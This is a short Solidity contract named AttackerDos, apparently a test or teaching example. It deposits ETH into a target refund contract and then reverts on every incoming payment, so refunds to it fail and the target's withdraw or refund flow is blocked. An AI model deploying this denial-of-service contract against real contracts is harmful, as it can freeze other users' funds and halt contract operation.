// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IRefundTarget {
    function deposit() external payable;
    function withdraw() external;
}

contract AttackerDos {
    IRefundTarget public target;

    constructor(address targetAddress) {
        target = IRefundTarget(targetAddress);
    }

    // Deposit ETH into the target contract
    function attack() external payable {
        target.deposit{value: msg.value}();
    }

    // Try to withdraw the deposit
    function attackWithdraw() external {
        target.withdraw();
    }

    // Reject incoming ETH
    receive() external payable {
        revert("Attacker refuses refund");
    }
}
